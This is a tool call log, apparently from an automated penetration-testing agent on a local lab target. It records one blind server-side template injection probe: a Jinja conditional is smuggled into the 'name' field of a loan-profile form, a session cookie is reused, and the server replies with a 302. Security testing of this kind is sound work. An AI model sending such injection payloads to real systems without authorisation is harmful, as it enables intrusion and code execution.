# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: blind_ssti_bool_true_test
- **Call ID**: 3KYp4GmtTh7Jq3Otr3KEngYv2sa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI'
https: auto
method: POST
post-params: name={% if 1==1 %}TRUE{% else %}FALSE{% endif %}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32806/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32806/profile)
[info] request packet (496 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32806
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI
Content-Length: 177

name=%7B%25+if+1%3D%3D1+%25%7DTRUE%7B%25+else+%25%7DFALSE%7B%25+endif+%25%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32806 is open
[info] dns: 147ns, connect: 264.54µs, server: 11.287808ms, total: 22.180501ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] response packet [size:469] saved to /home/djx/yakit-projects/temp/http-response-3677738613.txt
[info] response packet (469 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Tue, 08 Dec 2026 18:42:42 GMT
Content-Type: text/html; charset=utf-8
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
